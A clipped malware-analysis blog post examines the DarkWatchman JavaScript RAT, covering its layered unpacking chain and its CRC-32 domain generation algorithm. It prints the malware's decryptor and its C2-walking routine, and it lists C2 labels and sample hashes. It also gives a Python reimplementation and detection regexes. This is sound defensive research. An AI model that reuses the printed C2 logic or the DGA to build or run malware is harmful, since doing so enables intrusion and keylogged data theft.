---
title: The DGA of DarkWatchman
source: https://bin.re/blog/advent-of-dgas-day-15/
source_host: bin.re
clip_date: 2026-12-23T10:30:28+08:00
trace_id: c9a469cd-a3a7-4207-96c3-f308b9e0c077
content_hash: 2379c8dc0aa2f5d482a73707a4ff1167af5f8f0b6ead56c57e08a48a290c0670
status: synced
tags:
  - 恶意样本
  - 协议分析
series: null
feed_source: Johannes Bader·恶意软件逆向
ai_summary: DarkWatchman（Hive0117 使用的 JS RAT）的 DGA 藏在像素隐写、XOR、滚动密码与 AES 多层壳之后：每天生成 720 个候选域名，其 CRC-32 使用的多项式非标准，导致所有日期型标签都以 `f` 开头。
ai_summary_style: key-points
images_status:
  total: 1
  succeeded: 1
  failed_urls: []
notion_page_id: 43f75244-d011-8107-8f03-d4877cc350bc
ioc:
  cves: []
  cwes: []
  hashes:
    - 581309440da717a6cb94f38c7a631a50
    - 6bad65da724ad573961e7670c844808cf9d9c054
    - 903c2fec6a8f42547c6e3e66e5465fb1061c3e1d9aba8b6ca898dad587943490
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points）**
>
> DarkWatchman（Hive0117 使用的 JS RAT）的 DGA 藏在像素隐写、XOR、滚动密码与 AES 多层壳之后：每天生成 720 个候选域名，其 CRC-32 使用的多项式非标准，导致所有日期型标签都以 `f` 开头。
> 
> - **样本与壳链：** 木马化 `.NET` WinForms “Swartdogs Attendance” 程序，五级变换——位图像素列优先取通道（无加密的 PE）→ 第二张 32 位 PNG 加三字节循环 XOR（须跳过空白行）→ ConfuserEx 式常量解密（xorshift + LZMA，分块链接明文）加逐字节滚动 XOR/减法 → AES-256-CBC（固定密钥、全零 IV）。Stage 3 还会释放 `dynwrapx.dll`（DynamicWrapperX COM）、已用 AES 加密的 PowerShell 键盘记录器与 JScript 加载器，并以 `wscript.exe /E:jscript` 启动。
> - **域名构成：** 顶级域固定六个：`.xyz/.cfd/.sbs/.fun/.space/.biz.ua`；二级域是 20 个硬编码标签加 100 个日期型标签，共 720 个 URL/天/种子。
> - **生成算法：** 日期串取 UTC 日期前四段拼成（如 `Fri,20Nov2026`），用 CRC-32 哈希 `date+seed+i`，输出小写 8 位十六进制。种子默认 `3a4752d2`，存于注册表，因此可由 C2 替换。
> - **非常规 CRC：** 用常量 `4550947623`；JS 的位运算会按 32 位截断它，等效多项式并非标准 `0xEDB88320`。因此模拟一年 36,500 个标签全部以 `f` 开头（可作检测正则 `^f[0-9a-f]{7}`）。
> - **选择逻辑：** 先重试注册表缓存的 URL（最多 5 次）；失败则按标签与 TLD 逐组合 POST，首台回显 bot id 的 host 被接受并缓存；无 sleep、无单 URL 超时。C2 头为 `X-Client-Id/X-Client-Controller/X-Client-Ut`，命令以 820–840 状态码返回。

Advent of DGAs - Day 15

Today I’m investigating the following sample

| Field | Value |
| --- | --- |
| MD5 | `581309440da717a6cb94f38c7a631a50` |
| SHA1 | `6bad65da724ad573961e7670c844808cf9d9c054` |
| SHA256 | `903c2fec6a8f42547c6e3e66e5465fb1061c3e1d9aba8b6ca898dad587943490` |
| File size | 875,192 bytes |
| Format | PE32 executable,.NET assembly (WinForms GUI) |
| Architecture | x86 (Intel i386) |
| Language | C# /.NET |
| Runtime | .NET Framework (CLR) |
| VirusTotal | [View sample on VirusTotal](https://www.virustotal.com/gui/file/903c2fec6a8f42547c6e3e66e5465fb1061c3e1d9aba8b6ca898dad587943490) |

The sample is a trojanised copy of a small.NET WinForms program, a school-robotics *“Swartdogs Attendance”* tracker with the usual student list, check-in and mentor-code screens. It has a DGA, but it is well hidden using multiple layers.

Each layer hides the next with a different technique:

-   pixel steganography,
-   XOR,
-   a custom rolling cipher behind ConfuserEx-style constant encryption, and
-   AES.

The last layer **DarkWatchman**, a JavaScript RAT with a runtime-compiled C# keylogger first described by Prevailion in 2021 (site offline) and tracked by [IBM X-Force as Hive0117’s tool](https://www.ibm.com/think/x-force/new-hive0117-phishing-campaign-imitates-conscription-summons-deliver-darkwatchman-malware), which mentions the DGA but does not show it. Also one of the DGA domains, `4ad74aab.cfd`, is listed as *“DarkWatchman C2”* in the IOC table of [Intrinsec’s “Trouble in the air” report](https://www.intrinsec.com/wp-content/uploads/2025/11/INTRINSEC-2025-Threat-Report-Trouble_in_the_air.pdf). The report lists no other DGA domain, nor the algorithm itself.

## Unpacking

The malware chain has six stages:

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/0d59ccd21084feff.png) ![Unpacking chain, drawn to a single linear byte scale](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/0d59ccd21084feff.png)

In the following I describe each transformation:

### Stage 0 → Stage 1: A bitmap as a container

The WinForms code contains a loader hidden behind audio-themed method names. It reads a bitmap resource from the form’s resources and walks its pixels column by column, collecting the colour channels until it has the number of bytes it wants. There is no cipher: the pixel bytes are a PE file. The LINQ pipelines in the surrounding methods are dead code. The bytes are loaded as an assembly, and its constructor is called with three hex-encoded strings that turn out to be the name of a second bitmap and a key hint.

### Stage 1 → Stage 2: A second bitmap with a three-byte XOR

Stage 1 is a WinForms-looking assembly with unprintable names, control-flow flattening and a fake *“Royal Gas”* version resource. It fetches the second bitmap from Stage 0’s resources, a 32-bit PNG, and reads it with the same column-major walk, this time with four bytes per pixel:

-   the first four bytes of the stream give the payload length;
-   only the top part of each pixel column carries data, and the blank lower rows must be skipped or the PE is corrupt;
-   the payload is XORed with a repeating three-byte stream.

### Stage 2 → Stage 3: ConfuserEx-style constants and a rolling cipher

Stage 2 wraps a decoy “stochastic simulation” UI around a configuration-driven loader. It loads an embedded resource and decrypts it with a custom function whose resource name and key are both encrypted constants. The constants runtime works in three steps:

1.  A word table is decrypted block by block with a xorshift generator whose state is chained to the plaintext.
2.  The result is an LZMA stream that decompresses to a blob of constants.
3.  Five getters, one per generic type, map an id to an offset in that blob through a multiply-and-XOR scramble, each with its own parameters.

The getter type codes produce the resource name and a short key. The cipher on the resource is a rolling byte-wise XOR-and-subtract in which each byte is mixed with its successor, and its output is a plain PE32.

```csharp
// BSCdTfYOSP74GKCjjg.g23hSFKSUugbHEIKIZ
// Token: 0x060001E8 RID: 488 RVA: 0x0000CAA0 File Offset: 0x0000ACA0
public static byte[] GqV4q7sMN8(byte[] \u0020, string \u0020)
{
	byte[] array = g23hSFKSUugbHEIKIZ.S17o9jApK4(g23hSFKSUugbHEIKIZ.KsNoD6GjBQ(), \u0020);
	for (int i = 0; i <= \u0020.Length; i++)
	{
		\u0020[i % \u0020.Length] = g23hSFKSUugbHEIKIZ.rixoFrS6ED((g23hSFKSUugbHEIKIZ.kehoXINSQU((int)(\u0020[i % \u0020.Length] ^ array[i % array.Length])) - g23hSFKSUugbHEIKIZ.nljoUpaMpW(\u0020[(i + 1) % \u0020.Length]) + 256) % 256);
	}
	Array.Resize<byte>(ref \u0020, \u0020.Length - 1);
	return \u0020;
}
```

Decoding all constants also exposed stage 2’s own configuration: a scheduled-task command, a Defender exclusion, process-hollowing targets (`vbc.exe`, `MSBuild.exe`) and the matching API names.

### Stage 3 → Stage 4: AES blobs and a JScript wrapper

Stage 3 is not obfuscated. It writes a few random junk files to `%TEMP%` and drops three Base64 blobs under `%LOCALAPPDATA%`:

| Dropped file | Content |
| --- | --- |
| `dynwrapx.dll` | Blob 0, written as received, so still AES ciphertext. Decrypted it is the 13,312-byte DynamicWrapperX COM library, identified by its CLSID string |
| `Data\127195602` | AES(blob 1): the hex-encoded PowerShell keylogger |
| `Data\3610022385` | AES(blob 2): the JScript loader |

The cipher is AES-256-CBC with PKCS7 padding, a fixed key and an all-zero IV. Stage 3 then starts stage 4 (the loader) with `wscript.exe /E:jscript`.

### Stage 4 → Stage 5: The final Javascript

Stage 4 is one long hex string plus a decoder. Its strings are built from `String.fromCharCode(a^b, …)` expressions, which the unpacking script evaluates statically. The decoder stores a four-byte key in the registry under `HKCU\Software\Microsoft\Windows\DWM\fjhsfgds`, reads it back, XORs the hex data with it and passes the result to `eval()`.

The decoded stage 5 backdoor derives a bot id from the first eight characters of `MachineGuid`, copies itself to `%LOCALAPPDATA%` as `<id>0.js`, creates a hidden scheduled task, adds a Defender exclusion when elevated, resets restore points, and wipes browser history and cookies. The keylogger has no network code. It logs into the registry and the backdoor ships the data.

C2 traffic is a WinHTTP POST to `/index.php` with `X-Client-Id`, `X-Client-Controller` and `X-Client-Ut` headers, plus `X-Client-Sc` when a value named `scards` is stored. Commands come back as HTTP status codes in the 820–840 range and cover running executables, DLLs, cmd, WSH and PowerShell, evaluating JScript, self-update, file upload, and changing the timeout or C2 URL.

## The domain generation algorithm

Following the backdoor’s POST routine upwards, the DGA build URLs of this pattern:

```
"https://" + sld + tld + "/index.php". 
```

The top level domain (tld) comes from a fixed list of six:

`.xyz`, `.cfd`, `.sbs`, `.fun`, `.space`, `.biz.ua`

The second level domain (sld) comes from a candidate list of 120 entries: 20 hard-coded labels

`4ad74aab`, `bc0324ae`, `9243e231`, `9e8fae09`, `fa2b8b86`, `b170e747`, `27dd67e8`, `db49f51f`, `80ce6519`, `4e577395`, `791688a4`, `d79046bd`, `9203ebc7`, `942a8b18`, `6e93d646`, `54f484f2`, `d27ef8b8`, `bfd8690b`, `2d89e015`, `d3b79f13`

followed by 100 labels computed from the current date. The date string is the first four space-separated parts of the UTC date, with spaces removed:

```javascript
const formatted = new Date()
    .toUTCString()
    .split(" ")
    .slice(0, 4)
    .join("");
```

For example, `Fri,20Nov2026`. The second level domain then is the lower-case hex of a CRC-32 over that string, plus a seed and the loop counter:

```javascript
const sld = (i) => crc32(`${date}${seed}${i}`).toString(16).padStart(8, "0");
```

The seed is hard-coded to `3a4752d2` but can be replaced by the C2, which stores the new value in the registry.

The CRC is the interesting part. The table is built from a polynomial given in the source as a decimal constant larger than 32 bits:

```javascript
function crc32(r){for(var a,o=[],c=0;c<256;c++){a=c;for(var f=0;f<8;f++)a=1&a?4550947623^a>>>1:a>>>1;o[c]=a}
```

JavaScript’s bitwise operators truncate it to a 32-bit integer, which is not the standard CRC-32 polynomial. The standard value would be `0xEDB88320`. The practical effect is visible in the output: over a simulated year (36,500 labels) every dated label starts with `f`.

Selection works as follows: The backdoor first retries a URL cached in the registry from an earlier run (up to five attempts). If that fails, it walks the candidate list sld by sld and tld by tld and sends one POST per URL (`X-Client-Controller: 0`, body = bot id). The first host that answers with exactly the bot id is accepted and cached. If no URL answers, the whole walk repeats, re-reading the seed from the registry and the date from the clock, so a seed pushed by the C2 takes effect on the next pass. Nothing sleeps between attempts and there is no per-URL timeout beyond the WinHTTP defaults.

That gives 720 URLs per day per seed. The first 120 of those, the static slds in all tlds, never change. Only the dated second level domains depend on the date or seed.

```javascript
function get_current_domains(seed){
    var out = new Array();
    for(var i = 0;i < domains.length;i++) {
        out.push(domains[i]);
    }
    for(var i = 0;i < 100; i++) {
        out.push(int2hex32(crc32(gmt_date() + seed +i )));
    }
    return out;
}

function get_actually_url(){
    var url = cfg_get_param(uid+'c');
    if(url !== false) {
        if(srv_test_connect(url,5))
        return url;
    }
    while(1) {
        var seed = cfg_get_param(uid+'b');
        if( (!seed) || (seed==''))
            seed=default_seed;
        var current_domains = get_current_domains(seed);
        for(var i = 0; i < current_domains.length; i++) {
            var zones_len = url_zones.length;
            for(var j = 0; j < zones_len; j++) {
                url = url_prefix + current_domains[i] + url_zones[j] + url_suffix;
                if(srv_test_connect(url,1)) {
                    cfg_set_param(uid+'c',url);
                    return url;
                }
            }
        }
    }
}
```

## Python Reimplementation

The reference implementation below prints every domain the malware would try on a given day: 20 static second level domains and 100 algorithmically generated ones, each with the six tlds, 720 names in total. It takes the UTC date with `-d` (default: today) and the seed with `-s` (default: the value in the sample).

For 2026-11-20 and the default seed, the date string is `Fri,20Nov2026` and the first dated label is `f753d1c5`, giving `f753d1c5.xyz` as the first dated name.

```python
#!/usr/bin/env python3
import argparse
import datetime

TLD = [".xyz", ".cfd", ".sbs", ".fun", ".space", ".biz.ua"]
DEFAULT_SEED = "3a4752d2"
STATIC = ["4ad74aab", "bc0324ae", "9243e231", "9e8fae09", "fa2b8b86", "b170e747", "27dd67e8",
          "db49f51f", "80ce6519", "4e577395", "791688a4", "d79046bd", "9203ebc7", "942a8b18",
          "6e93d646", "54f484f2", "d27ef8b8", "bfd8690b", "2d89e015", "d3b79f13"]
DAYS = ["Mon", "Tue", "Wed", "Thu", "Fri", "Sat", "Sun"]
MONTHS = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"]

# The sample's polynomial is the decimal constant 4550947623. JScript's XOR
# truncates it to 32 bits, so the effective polynomial is not the standard one.
POLY = 4550947623 & 0xFFFFFFFF

_TABLE = []
for _c in range(256):
    _a = _c
    for _ in range(8):
        _a = (POLY ^ (_a >> 1)) if _a & 1 else (_a >> 1)
    _TABLE.append(_a)


def crc32(s):
    n = 0xFFFFFFFF
    for ch in s:
        n = (n >> 8) ^ _TABLE[(n ^ ord(ch)) & 0xFF]
    return (n ^ 0xFFFFFFFF) & 0xFFFFFFFF


def gmt_date(day):
    # toUTCString().split(" ") parts 0..3 joined: "Fri," "20" "Nov" "2026".
    # Windows Script Host does not zero-pad the day; V8/Node does.
    d = ("%d") % day.day
    return DAYS[day.weekday()] + "," + d + MONTHS[day.month - 1] + str(day.year)


def labels(day, seed=DEFAULT_SEED):
    gd = gmt_date(day)
    return STATIC + ["%08x" % crc32(gd + seed + str(i)) for i in range(100)]


def main():
    ap = argparse.ArgumentParser(description="DarkWatchman CRC-32 DGA (offline reference)")
    ap.add_argument("-d", "--date", help="YYYY-MM-DD (UTC); default: today")
    ap.add_argument("-s", "--seed", default=DEFAULT_SEED,
                    help="salt string (default: %(default)s, the value in the sample)")
    a = ap.parse_args()

    if a.date:
        day = datetime.datetime.strptime(a.date, "%Y-%m-%d").date()
    else:
        day = datetime.datetime.now(datetime.timezone.utc).date()

    for label in labels(day, a.seed):
        for zone in TLD:
            print(label + zone)


if __name__ == "__main__":
    main()
```

## Characteristics

| property | value |
| --- | --- |
| type | TDD-H-N (Plohmann et al. taxonomy: time-dependent, deterministic, hash-based) |
| seeding | time-dependent (UTC date) plus a salt that the C2 can change |
| generation scheme | hashing: CRC-32 (non-standard polynomial) over date + salt + counter, plus a hard-coded list |
| seed | date string and salt; default salt hard-coded |
| domain change frequency | every day (dated labels); static labels never change |
| unique domains (per day) | 100 dated + 20 static labels, 720 FQDNs with the six zones, per salt |
| sequence | sequential: static labels first, then dated labels in counter order; zones cycle inside each label |
| wait time between domains | none; one POST per URL with WinHTTP default timeouts, TLS errors ignored |
| top level domains | `.xyz`, `.cfd`, `.sbs`, `.fun`, `.space`, `.biz.ua` |
| second level characters | 8 lower-case hex characters |
| regex | `^[0-9a-f]{8}\.(xyz\|cfd\|sbs\|fun\|space\|biz\.ua)$`; dated labels also match `^f[0-9a-f]{7}` |
| second level domain length | 8   |

## References

-   [Trouble in the air: A spree of campaigns targeting the aerospace industry in Russia (Intrinsec)](https://www.intrinsec.com/wp-content/uploads/2025/11/INTRINSEC-2025-Threat-Report-Trouble_in_the_air.pdf), the source of the `4ad74aab[.]cfd` C2 listing.
-   [New Hive0117 phishing campaign imitates conscription summons to deliver DarkWatchman malware (IBM X-Force)](https://www.ibm.com/think/x-force/new-hive0117-phishing-campaign-imitates-conscription-summons-deliver-darkwatchman-malware)
-   [A Comprehensive Measurement Study of Domain Generating Malware (Plohmann et al., USENIX Security 2016)](https://www.usenix.org/conference/usenixsecurity16/technical-sessions/presentation/plohmann), the taxonomy used in the characteristics table.
-   [DarkWatchman (Malpedia)](https://malpedia.caad.fkie.fraunhofer.de/details/js.darkwatchman)
-   [DarkWatchman, S0673 (MITRE ATT&CK)](https://attack.mitre.org/software/S0673)
-   [New DarkWatchman malware strain detected in the Windows registry (Bitdefender)](https://www.bitdefender.com/blog/hotforsecurity/new-darkwatchman-malware-strain-detected-in-the-windows-registry)

## About this post

-   [December 15, 2026](https://bin.re//2026/12)
-   [reverse engineering](https://bin.re/category/reverse-engineering)
-   [advent of dgas](https://bin.re/tag/advent-of-dgas) [malware analysis](https://bin.re/tag/malware-analysis) [dga](https://bin.re/tag/dga)
-   no comments

Table of Contents

-   [Unpacking](#unpacking)
    -   [Stage 0 → Stage 1: A bitmap as a container](#ZgotmplZ)
    -   [Stage 1 → Stage 2: A second bitmap with a three-byte XOR](#ZgotmplZ)
    -   [Stage 2 → Stage 3: ConfuserEx-style constants and a rolling cipher](#ZgotmplZ)
    -   [Stage 3 → Stage 4: AES blobs and a JScript wrapper](#ZgotmplZ)
    -   [Stage 4 → Stage 5: The final Javascript](#ZgotmplZ)
-   [The domain generation algorithm](#the-domain-generation-algorithm)
-   [Python Reimplementation](#python-reimplementation)
-   [Characteristics](#characteristics)
-   [References](#references)

Advent of DGAs

This post is part of Advent of DGAs, a daily series in which I look at one malware sample that appears to use a domain generation algorithm (DGA). Check out [all parts of the series](https://bin.re/tag/advent-of-dgas/).

I’m working with samples I don’t expect to be relevant to current threats. To keep up with the daily schedule, I spend only a short time on each one, so the write-ups are closer to research notes than exhaustive analyses. I also use AI to help with the analysis and writing.

Malpedia

For more information about the malware in this blog post see the [Malpedia entry on DarkWatchman](https://malpedia.caad.fkie.fraunhofer.de/details/js.darkwatchman).
